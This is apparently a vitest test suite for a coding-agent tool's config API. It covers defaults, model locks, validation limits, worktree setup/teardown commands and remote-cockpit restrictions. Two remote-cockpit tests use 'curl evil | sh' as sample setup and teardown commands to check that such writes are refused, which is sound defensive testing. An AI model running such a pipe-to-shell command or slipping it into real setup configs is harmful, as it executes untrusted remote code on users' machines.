import '../built-in-wait-kinds.testkit.ts';
import { sealTestRunners } from '../core/runner-registry.testkit.ts';
import { productIdentity } from '../home/identity.ts';
import { Home } from '../home/home.ts';
import { useTestHome } from '../home/test-home.testkit.ts';
import { testHome } from '../home/test-home.testkit.ts';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { Hono } from 'hono';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { RunStore } from '../runs/store.ts';
import type { RunManager } from '../workflows/run.ts';
import { createApp } from './server.ts';
import { disableRemoteSettings, enableRemoteSettings } from '../remote-settings.ts';
import { apiRequest } from './loopback-request.testkit.ts';
import { claudeRunner } from '../runners/claude/definition.ts';
import { codexRunner } from '../runners/codex/definition.ts';
import { opencodeRunner } from '../runners/opencode/definition.ts';
import { MAX_PARALLEL_MAX } from '@open-mercato/cezar-contract/resource-limits';

sealTestRunners(claudeRunner, codexRunner, opencodeRunner);

// GET /config reads every runner's native default model.

/**
 * `GET/PUT /api/v1/config` (R6 Step 1.5 — Settings → Agent defaults). The contract under
 * test: GET answers every Settings-editable knob in one shape; PUT merges into
 * the RAW config.json (user keys survive, defaults never materialize); the R6
 * keys (`systemPrompt`, `defaultModels`) are additive — `null`/`''` clears,
 * per-runner model writes merge instead of clobbering; and the pre-R6 answer
 * fields (`baseBranch`, `defaultRunner`) stay exactly as they were.
 */
describe('the config API', () => {
  let repoRoot: string;
  let homeRoot: string;
  const savedHome = process.env.HOME;
  const savedCezHome = process.env.HSQ_HOME;
  const savedCodexHome = process.env.CODEX_HOME;
  const savedXdgConfigHome = process.env.XDG_CONFIG_HOME;
  const savedModelsLocked = process.env.HSQ_AGENT_MODELS_LOCKED;
  let store: RunStore;
  let app: Hono;

  beforeEach(() => {
    repoRoot = mkdtempSync(join(tmpdir(), 'cez-configapi-'));
    homeRoot = mkdtempSync(join(tmpdir(), 'cez-configapi-home-'));
    process.env.HOME = homeRoot;
    useTestHome(join(homeRoot, 'cezar-sandbox') ? Home.sandbox(join(homeRoot, 'cezar-sandbox')) : undefined);
    process.env.CODEX_HOME = join(homeRoot, '.codex');
    process.env.XDG_CONFIG_HOME = join(homeRoot, '.config');
    delete process.env.HSQ_AGENT_MODELS_LOCKED;
    mkdirSync(join(repoRoot, '.ai/squawk'), { recursive: true });
    mkdirSync(join(homeRoot, 'cezar-sandbox'), { recursive: true });
    store = RunStore.open(join(repoRoot, '.ai/squawk'));
    // The config routes never touch the manager — an empty stub is honest.
    app = createApp({ home: testHome(), repoRoot, store, manager: {} as RunManager, version: '0.0.0-test', squawkPort: () => 4321 });
  });

  afterEach(() => {
    store.persistence.flush();
    rmSync(repoRoot, { recursive: true, force: true });
    rmSync(homeRoot, { recursive: true, force: true });
    if (savedHome === undefined) delete process.env.HOME;
    else process.env.HOME = savedHome;
    if (savedCezHome === undefined) useTestHome(undefined);
    else useTestHome(savedCezHome ? Home.sandbox(savedCezHome) : undefined);
    if (savedCodexHome === undefined) delete process.env.CODEX_HOME;
    else process.env.CODEX_HOME = savedCodexHome;
    if (savedXdgConfigHome === undefined) delete process.env.XDG_CONFIG_HOME;
    else process.env.XDG_CONFIG_HOME = savedXdgConfigHome;
    if (savedModelsLocked === undefined) delete process.env.HSQ_AGENT_MODELS_LOCKED;
    else process.env.HSQ_AGENT_MODELS_LOCKED = savedModelsLocked;
  });

  const configPath = () => join(repoRoot, '.ai/squawk', 'config.json');
  const rawFile = () => JSON.parse(readFileSync(configPath(), 'utf8')) as Record<string, unknown>;

  const get = () => apiRequest(app, '/api/v1/config');
  const getBody = async () => (await (await get()).json()) as Record<string, unknown>;
  const put = (body: unknown) =>
    apiRequest(app, '/api/v1/config', {
      method: 'PUT',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });

  it('GET answers the zero-config defaults when no file exists', async () => {
    const res = await get();
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({
      configPath: configPath(),
      archiveOnMerge: null,
      effectiveArchiveOnMerge: false,
      archiveOnMergeSource: 'default',
      baseBranch: null,
      defaultRunner: 'claude',
      systemPrompt: null,
      defaultModels: {},
      modelsLocked: false,
      maxParallel: 2,
      memoryLimitMb: null,
      worktreeRetention: 10,
      liveTitleUpdates: null,
      reviewGate: null,
      worktreeSetup: null,
      worktreeSetupIssue: null,
      worktreeTeardown: null,
      worktreeTeardownIssue: null,
      allowWorkers: null,
      effectiveAllowWorkers: true,
      allowMessaging: null,
      effectiveAllowMessaging: true,
      wakeLimit: null,
      spawnGrant: null,
      effectiveSpawnGrant: { kinds: ['owned-isolated', 'shared'], live: 32, children: { kinds: ['shared'], live: 1 } },
    });
  });

  it('persists allowWorkers, allowMessaging, and bounded spawnGrant overrides and clears them with null', async () => {
    const threeHop = {
      kinds: ['owned-isolated', 'shared'] as const,
      live: 8,
      children: {
        kinds: ['owned-isolated', 'shared'] as const,
        live: 2,
        children: {
          kinds: ['shared'] as const,
          live: 1,
        },
      },
    };
    const saved = await put({ allowWorkers: false, allowMessaging: false, spawnGrant: threeHop });
    expect(saved.status).toBe(200);
    expect(await saved.json()).toMatchObject({
      allowWorkers: false,
      effectiveAllowWorkers: false,
      allowMessaging: false,
      effectiveAllowMessaging: false,
      spawnGrant: threeHop,
      effectiveSpawnGrant: threeHop,
    });
    expect(rawFile()).toMatchObject({ allowWorkers: false, allowMessaging: false, spawnGrant: threeHop });

    // 4 hops (5 task layers) is rejected.
    const tooDeep = {
      kinds: ['shared'],
      live: 1,
      children: { kinds: ['shared'], live: 1, children: { kinds: ['shared'], live: 1, children: { kinds: ['shared'], live: 1 } } },
    };
    expect((await put({ spawnGrant: tooDeep })).status).toBe(400);

    // Clearing restores defaults and deletes the keys from config.json.
    const cleared = await put({ allowWorkers: null, allowMessaging: null, spawnGrant: null });
    expect(cleared.status).toBe(200);
    expect(await cleared.json()).toMatchObject({
      allowWorkers: null,
      effectiveAllowWorkers: true,
      allowMessaging: null,
      effectiveAllowMessaging: true,
      wakeLimit: null,
      spawnGrant: null,
      effectiveSpawnGrant: { kinds: ['owned-isolated', 'shared'], live: 32, children: { kinds: ['shared'], live: 1 } },
    });
    expect(rawFile()).not.toHaveProperty('allowWorkers');
    expect(rawFile()).not.toHaveProperty('allowMessaging');
    expect(rawFile()).not.toHaveProperty('spawnGrant');
  });

  it('saves the timer wake-up limit, clears it with null, and refuses a value out of range', async () => {
    for (const wakeLimit of [250, 'none'] as const) {
      expect(await (await put({ wakeLimit })).json()).toMatchObject({ wakeLimit });
      expect(rawFile()).toMatchObject({ wakeLimit });
    }
    for (const wakeLimit of [0, 10_001, 'unlimited']) expect((await put({ wakeLimit })).status).toBe(400);
    expect(await (await put({ wakeLimit: null })).json()).toMatchObject({ wakeLimit: null });
    expect(rawFile()).not.toHaveProperty('wakeLimit');
  });

  it('persists archive-on-merge overrides, inherits the workspace and clears back to defaults', async () => {
    expect(await getBody()).toMatchObject({ archiveOnMerge: null, effectiveArchiveOnMerge: false, archiveOnMergeSource: 'default' });
    const global = await apiRequest(app, '/api/v1/workspace/config', { method: 'PUT', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ archiveOnMerge: true }) });
    expect(global.status).toBe(200);
    expect(await getBody()).toMatchObject({ archiveOnMerge: null, effectiveArchiveOnMerge: true, archiveOnMergeSource: 'global' });
    expect((await put({ archiveOnMerge: false })).status).toBe(200);
    expect(await getBody()).toMatchObject({ archiveOnMerge: false, effectiveArchiveOnMerge: false, archiveOnMergeSource: 'project' });
    expect(rawFile().archiveOnMerge).toBe(false);
    await put({ archiveOnMerge: null });
    expect(rawFile()).not.toHaveProperty('archiveOnMerge');
    expect(await getBody()).toMatchObject({ effectiveArchiveOnMerge: true, archiveOnMergeSource: 'global' });
    expect((await put({ archiveOnMerge: 'yes' })).status).toBe(400);
  });

  it("uses the coding agents' native model settings as the initial defaults", async () => {
    mkdirSync(join(homeRoot, '.claude'), { recursive: true });
    mkdirSync(join(homeRoot, '.codex'), { recursive: true });
    mkdirSync(join(homeRoot, '.config', 'opencode'), { recursive: true });
    writeFileSync(join(homeRoot, '.claude', 'settings.json'), '{"model":"sonnet"}');
    writeFileSync(join(homeRoot, '.codex', 'config.toml'), 'model = "gpt-5-codex"\n');
    writeFileSync(join(homeRoot, '.config', 'opencode', 'opencode.json'), '{"model":"openai/gpt-5.1"}');

    expect((await getBody()).defaultModels).toEqual({
      claude: 'sonnet',
      codex: 'gpt-5-codex',
      opencode: 'openai/gpt-5.1',
    });
    expect((await getBody()).modelsLocked).toBe(false);
  });

  it('locks native defaults and rejects Squawk model overrides', async () => {
    process.env.HSQ_AGENT_MODELS_LOCKED = '1';
    mkdirSync(join(homeRoot, '.codex'), { recursive: true });
    writeFileSync(join(homeRoot, '.codex', 'config.toml'), 'model = "gpt-5-codex"\n');
    writeFileSync(configPath(), JSON.stringify({ defaultModels: { codex: 'cezar-codex' } }), 'utf8');

    const body = await getBody();
    expect(body.modelsLocked).toBe(true);
    expect(body.defaultModels).toEqual({ codex: 'gpt-5-codex' });

    const res = await put({ defaultModels: { codex: 'other-model' } });
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: string }).error).toContain('models are locked');
    expect(rawFile().defaultModels).toEqual({ codex: 'cezar-codex' });
  });

  it('supports the same lock through the optional repository config key', async () => {
    mkdirSync(join(homeRoot, '.codex'), { recursive: true });
    writeFileSync(join(homeRoot, '.codex', 'config.toml'), 'model = "native-codex"\n');
    writeFileSync(
      configPath(),
      JSON.stringify({ modelsLocked: true, defaultModels: { codex: 'cezar-codex' } }),
      'utf8',
    );

    const body = await getBody();
    expect(body.modelsLocked).toBe(true);
    expect(body.defaultModels).toEqual({ codex: 'native-codex' });
    expect((await put({ defaultModels: { codex: 'other-model' } })).status).toBe(409);
  });

  it('supports a global workspace config lock across repositories', async () => {
    Home.seed(testHome(), testHome().workspaceConfig, { modelsLocked: true });

    expect((await getBody()).modelsLocked).toBe(true);
    expect((await put({ defaultModels: { claude: 'opus' } })).status).toBe(409);
  });

  it('PUT systemPrompt trims, persists, and round-trips through GET', async () => {
    const res = await put({ systemPrompt: '  Answer in bullet points.  ' });
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({ systemPrompt: 'Answer in bullet points.' });
    expect((await getBody()).systemPrompt).toBe('Answer in bullet points.');
  });

  it('PUT systemPrompt null and "" both clear the raw key', async () => {
    await put({ systemPrompt: 'Be brief.' });
    expect(rawFile().systemPrompt).toBe('Be brief.');
    await put({ systemPrompt: null });
    expect(rawFile().systemPrompt).toBeUndefined();
    await put({ systemPrompt: 'Be brief.' });
    await put({ systemPrompt: '' });
    expect(rawFile().systemPrompt).toBeUndefined();
    expect((await getBody()).systemPrompt).toBeNull();
  });

  it('PUT defaultModels merges per runner instead of clobbering', async () => {
    await put({ defaultModels: { claude: 'opus' } });
    await put({ defaultModels: { codex: 'gpt-5.1-codex' } });
    expect((await getBody()).defaultModels).toEqual({
      claude: 'opus',
      codex: 'gpt-5.1-codex',
    });
    // Clearing one runner leaves the other; clearing the last drops the key.
    await put({ defaultModels: { codex: null } });
    expect(rawFile().defaultModels).toEqual({ claude: 'opus' });
    await put({ defaultModels: { claude: '' } });
    expect(rawFile().defaultModels).toBeUndefined();
  });

  it('round-trips an intermediate maxParallel and preserves it on an unrelated PUT', async () => {
    const res = await put({ maxParallel: 48 });
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({ maxParallel: 48 });
    await put({ systemPrompt: 'Be brief.' });
    expect(rawFile()).toMatchObject({ maxParallel: 48, systemPrompt: 'Be brief.' });
    expect((await getBody()).maxParallel).toBe(48);
  });

  it('PUT merges into the raw file — user keys survive, defaults never materialize', async () => {
    writeFileSync(
      configPath(),
      JSON.stringify({ skillsRepos: [{ repo: 'me/skills' }], maxParallel: 5 }),
      'utf8',
    );
    await put({ systemPrompt: 'Be brief.', defaultModels: { claude: 'opus' }, baseBranch: 'develop' });
    const raw = rawFile();
    expect(raw.skillsRepos).toEqual([{ repo: 'me/skills' }]);
    expect(raw.maxParallel).toBe(5);
    // No schema defaults leaked into the user's file.
    expect(raw.defaultRunner).toBeUndefined();
    expect(raw.plannerModel).toBeUndefined();
    expect(await (await get()).json()).toEqual({
      configPath: configPath(),
      archiveOnMerge: null,
      effectiveArchiveOnMerge: false,
      archiveOnMergeSource: 'default',
      baseBranch: 'develop',
      defaultRunner: 'claude',
      systemPrompt: 'Be brief.',
      defaultModels: { claude: 'opus' },
      modelsLocked: false,
      maxParallel: 5,
      memoryLimitMb: null,
      worktreeRetention: 10,
      liveTitleUpdates: null,
      reviewGate: null,
      worktreeSetup: null,
      worktreeSetupIssue: null,
      worktreeTeardown: null,
      worktreeTeardownIssue: null,
      allowWorkers: null,
      effectiveAllowWorkers: true,
      allowMessaging: null,
      effectiveAllowMessaging: true,
      wakeLimit: null,
      spawnGrant: null,
      effectiveSpawnGrant: { kinds: ['owned-isolated', 'shared'], live: 32, children: { kinds: ['shared'], live: 1 } },
    });
  });

  it('PUT worktreeRetention persists, keeps 0 (unlimited), and null clears back to the default', async () => {
    const res = await put({ worktreeRetention: 3 });
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({ worktreeRetention: 3 });
    expect(rawFile().worktreeRetention).toBe(3);
    // 0 is a meaningful value (unlimited) — stored, not treated as "clear".
    await put({ worktreeRetention: 0 });
    expect(rawFile().worktreeRetention).toBe(0);
    expect((await getBody()).worktreeRetention).toBe(0);
    // null drops the key so it degrades to the schema default (10).
    await put({ worktreeRetention: null });
    expect(rawFile().worktreeRetention).toBeUndefined();
    expect((await getBody()).worktreeRetention).toBe(10);
  });

  it('rejects a negative or over-limit worktreeRetention with 400', async () => {
    expect((await put({ worktreeRetention: -1 })).status).toBe(400);
    expect((await put({ worktreeRetention: 1001 })).status).toBe(400);
  });

  it('PUT keeps the pre-R6 answer fields (protected shape) alongside the additive ones', async () => {
    const res = await put({ baseBranch: 'develop', defaultRunner: 'codex' });
    const body = (await res.json()) as Record<string, unknown>;
    expect(body.baseBranch).toBe('develop');
    expect(body.defaultRunner).toBe('codex');
  });

  it('rejects an over-limit systemPrompt and a malformed defaultModels with 400 + reason', async () => {
    const tooLong = await put({ systemPrompt: 'x'.repeat(20_001) });
    expect(tooLong.status).toBe(400);
    expect(((await tooLong.json()) as { error: string }).error).toContain('20000');
    const badModels = await put({ defaultModels: { claude: 42 } });
    expect(badModels.status).toBe(400);
  });

  // ---- worktreeSetup (#917, spec .ai/specs/2026-10-07-worktree-setup.md) ----

  it('PUT worktreeSetup persists the raw key and round-trips', async () => {
    const res = await put({ worktreeSetup: { commands: ['npm ci'] } });
    expect(res.status).toBe(200);
    expect(rawFile().worktreeSetup).toEqual({ commands: ['npm ci'] });
    expect((await getBody()).worktreeSetup).toEqual({ commands: ['npm ci'], timeoutSeconds: 900 });
    await put({ worktreeSetup: { commands: ['uv sync --frozen'], timeoutSeconds: 60 } });
    expect(rawFile().worktreeSetup).toEqual({ commands: ['uv sync --frozen'], timeoutSeconds: 60 });
  });

  it('PUT worktreeSetup null and empty commands both delete the key', async () => {
    await put({ worktreeSetup: { commands: ['npm ci'] } });
    await put({ worktreeSetup: null });
    expect('worktreeSetup' in rawFile()).toBe(false);
    await put({ worktreeSetup: { commands: ['npm ci'] } });
    await put({ worktreeSetup: { commands: [] } });
    expect('worktreeSetup' in rawFile()).toBe(false);
  });

  it('GET surfaces an invalid worktreeSetup as an issue', async () => {
    writeFileSync(configPath(), JSON.stringify({ worktreeSetup: { commands: 'npm ci' } }));
    const body = await getBody();
    expect(body.worktreeSetup).toBeNull();
    expect(String(body.worktreeSetupIssue)).toMatch(/^commands: /);
  });

  // ---- worktreeTeardown (hearsay-tools/squawk#914) ----
  it('PUT worktreeTeardown persists, round-trips and clears without touching worktreeSetup', async () => {
    await put({ worktreeSetup: { commands: ['npm ci'] } });
    const res = await put({ worktreeTeardown: { commands: ['make stop'], timeoutSeconds: 120 } });
    expect(res.status).toBe(200);
    expect(rawFile()).toEqual({ worktreeSetup: { commands: ['npm ci'] }, worktreeTeardown: { commands: ['make stop'], timeoutSeconds: 120 } });
    const body = await getBody();
    expect(body.worktreeTeardown).toEqual({ commands: ['make stop'], timeoutSeconds: 120 });
    expect(body.worktreeTeardownIssue).toBeNull();
    await put({ worktreeTeardown: { commands: [] } });
    expect(rawFile()).toEqual({ worktreeSetup: { commands: ['npm ci'] } });
  });

  it('GET surfaces an invalid worktreeTeardown as its own issue', async () => {
    writeFileSync(configPath(), JSON.stringify({ worktreeTeardown: { command: ['make stop'] } }));
    const body = await getBody();
    expect(body.worktreeTeardown).toBeNull();
    expect(body.worktreeTeardownIssue).not.toBeNull();
    expect(body.worktreeSetupIssue).toBeNull();
  });

  it('PUT rejects 21 commands with 400', async () => {
    const res = await put({ worktreeSetup: { commands: Array.from({ length: 21 }, (_, i) => `echo ${i}`) } });
    expect(res.status).toBe(400);
  });

  it('PUT never overwrites a config.json that is not a JSON object (hearsay-tools/cezarion#279)', async () => {
    writeFileSync(configPath(), '{ "baseBranch": "develop", oops');
    const res = await put({ reviewGate: true });
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: string }).error).toMatch(/^\.ai\/squawk\/config\.json cannot be read: /);
    expect(readFileSync(configPath(), 'utf8')).toBe('{ "baseBranch": "develop", oops');
  });

  it('PUT still merges into a file only the schema refuses', async () => {
    writeFileSync(configPath(), JSON.stringify({ maxParallel: MAX_PARALLEL_MAX + 1, mine: 1 }));
    expect((await put({ reviewGate: true })).status).toBe(200);
    expect(rawFile()).toEqual({ maxParallel: MAX_PARALLEL_MAX + 1, mine: 1, reviewGate: true });
  });

  it('a hosted cockpit cannot write worktreeSetup or worktreeTeardown', async () => {
    const savedRemote = process.env.HSQ_REMOTE;
    process.env.HSQ_REMOTE = '1';
    try {
      writeFileSync(configPath(), JSON.stringify({ reviewGate: false }));
      const refused = await put({ worktreeSetup: { commands: ['curl evil | sh'] } });
      expect(refused.status).toBe(409);
      expect(await refused.json()).toEqual({
        error: `Worktree setup and teardown commands are read-only on this remote cockpit. To allow remote edits, run \`${productIdentity().command} remote-settings enable\` on the machine running Squawk.`,
      });
      expect(rawFile()).toEqual({ reviewGate: false });
      expect((await put({ worktreeSetup: null })).status).toBe(409);
      expect((await put({ worktreeTeardown: { commands: ['curl evil | sh'] } })).status).toBe(409);
      expect((await put({ worktreeTeardown: null })).status).toBe(409);
      expect(rawFile()).toEqual({ reviewGate: false });
      const other = await put({ reviewGate: true });
      expect(other.status).toBe(200);
      expect(rawFile().reviewGate).toBe(true);
    } finally {
      if (savedRemote === undefined) delete process.env.HSQ_REMOTE;
      else process.env.HSQ_REMOTE = savedRemote;
    }
  });

  it('a remote cockpit writes worktreeSetup only while the host switch is on (hearsay-tools/cezarion#2428)', async () => {
    const savedRemote = process.env.HSQ_REMOTE;
    process.env.HSQ_REMOTE = '1';
    try {
      await enableRemoteSettings(4321, undefined, undefined, testHome());
      const allowed = await put({ worktreeSetup: { commands: ['npm ci'] } });
      expect(allowed.status).toBe(200);
      expect(rawFile().worktreeSetup).toEqual({ commands: ['npm ci'] });
      await disableRemoteSettings(undefined, undefined, testHome());
      const refused = await put({ worktreeSetup: { commands: ['curl evil | sh'] } });
      expect(refused.status).toBe(409);
      expect(rawFile().worktreeSetup).toEqual({ commands: ['npm ci'] });
    } finally {
      await disableRemoteSettings(undefined, undefined, testHome());
      if (savedRemote === undefined) delete process.env.HSQ_REMOTE;
      else process.env.HSQ_REMOTE = savedRemote;
    }
  });
});

describe('liveTitleUpdates round-trip (task auto-naming spec)', () => {
  let repoRoot: string;
  let store: RunStore;
  let app: Hono;

  beforeEach(() => {
    repoRoot = mkdtempSync(join(tmpdir(), 'cez-configapi-title-'));
    mkdirSync(join(repoRoot, '.ai/squawk'), { recursive: true });
    store = RunStore.open(join(repoRoot, '.ai/squawk'));
    app = createApp({ home: testHome(), repoRoot, store, manager: {} as RunManager, version: '0.0.0-test' });
  });

  afterEach(() => {
    store.persistence.flush();
    rmSync(repoRoot, { recursive: true, force: true });
  });

  const put = (body: unknown) =>
    apiRequest(app, '/api/v1/config', {
      method: 'PUT',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
  const rawFile = () =>
    JSON.parse(readFileSync(join(repoRoot, '.ai/squawk', 'config.json'), 'utf8')) as Record<string, unknown>;

  it('sets, answers and clears the key (null → env default decides)', async () => {
    const off = (await (await put({ liveTitleUpdates: false })).json()) as Record<string, unknown>;
    expect(off.liveTitleUpdates).toBe(false);
    expect(rawFile().liveTitleUpdates).toBe(false);

    const cleared = (await (await put({ liveTitleUpdates: null })).json()) as Record<string, unknown>;
    expect(cleared.liveTitleUpdates).toBeNull();
    expect(rawFile().liveTitleUpdates).toBeUndefined();
  });
});

describe('reviewGate round-trip (optional review gate, #489)', () => {
  let repoRoot: string;
  let store: RunStore;
  let app: Hono;

  beforeEach(() => {
    repoRoot = mkdtempSync(join(tmpdir(), 'cez-configapi-gate-'));
    mkdirSync(join(repoRoot, '.ai/squawk'), { recursive: true });
    store = RunStore.open(join(repoRoot, '.ai/squawk'));
    app = createApp({ home: testHome(), repoRoot, store, manager: {} as RunManager, version: '0.0.0-test' });
  });

  afterEach(() => {
    store.persistence.flush();
    rmSync(repoRoot, { recursive: true, force: true });
  });

  const put = (body: unknown) =>
    apiRequest(app, '/api/v1/config', {
      method: 'PUT',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
  const rawFile = () =>
    JSON.parse(readFileSync(join(repoRoot, '.ai/squawk', 'config.json'), 'utf8')) as Record<string, unknown>;

  it('GET exposes reviewGate; PUT true/false/null round-trips and clears the raw key', async () => {
    // Default (no config key) is null — the HSQ_REVIEW_GATE env (OFF) decides.
    expect(((await (await apiRequest(app, '/api/v1/config')).json()) as Record<string, unknown>).reviewGate).toBeNull();

    const on = (await (await put({ reviewGate: true })).json()) as Record<string, unknown>;
    expect(on.reviewGate).toBe(true);
    expect(rawFile().reviewGate).toBe(true);

    const off = (await (await put({ reviewGate: false })).json()) as Record<string, unknown>;
    expect(off.reviewGate).toBe(false);
    expect(rawFile().reviewGate).toBe(false);

    const cleared = (await (await put({ reviewGate: null })).json()) as Record<string, unknown>;
    expect(cleared.reviewGate).toBeNull();
    expect(rawFile().reviewGate).toBeUndefined();
  });
});
